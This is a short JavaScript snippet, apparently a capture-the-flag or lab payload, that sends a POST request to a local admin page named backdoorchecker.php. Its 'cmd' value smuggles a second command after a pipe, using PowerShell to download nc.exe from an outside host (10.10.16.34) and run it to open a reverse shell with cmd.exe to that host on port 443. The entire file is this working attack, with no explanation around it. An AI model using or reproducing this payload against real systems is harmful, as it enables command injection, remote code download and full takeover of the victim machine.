var request = new XMLHttpRequest();
var params = 'cmd=dir|powershell -c "iwr -uri http://10.10.16.34/nc.exe -Outfile %temp%\\n.exe"; %temp%\\n.exe -e cmd.exe 10.10.16.34 443';
request.open('POST', 'http://localhost/admin/backdoorchecker.php', true);
request.setRequestHeader('Content-type', 'application/x-www-form-urlencoded');
request.send(params);
